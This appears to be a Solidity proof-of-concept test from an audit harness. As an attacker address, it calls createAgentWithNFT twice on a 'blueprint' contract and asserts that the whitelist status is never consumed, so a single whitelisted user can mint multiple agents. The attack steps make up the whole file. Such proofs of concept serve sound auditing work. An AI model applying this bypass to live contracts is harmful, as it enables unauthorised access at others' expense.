// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L07_r1 is ExhibitHarness {
    MockERC721 internal nft;

    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA11CE);
        address normalWorker = workerAddress;

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);

        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "attacker not whitelisted");

        bytes32 p1 = keccak256(abi.encodePacked("project-1"));
        bytes32 p2 = keccak256(abi.encodePacked("project-2"));

        vm.startPrank(attacker);

        bool ok1 = _bypass(
            "whitelistedCreatesAgentViaNFT_selfWorker",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                p1, "proposal-1", attacker, "server-1", 1
            )
        );
        assertTrue(ok1, "first NFT agent creation bypass failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status consumed");

        bool ok2 = _bypass(
            "whitelistedCreatesAgentViaNFT_otherWorker",
            address(blueprint),
            abi.encodeWithSignature(
                "createAgentWithNFT(bytes32,string,address,string,uint256)",
                p2, "proposal-2", normalWorker, "server-2", 2
            )
        );
        assertTrue(ok2, "second NFT agent creation bypass failed");
        assertEq(uint8(blueprint.whitelistUsers(attacker)), 1, "whitelist status consumed after second");

        vm.stopPrank();
    }
}
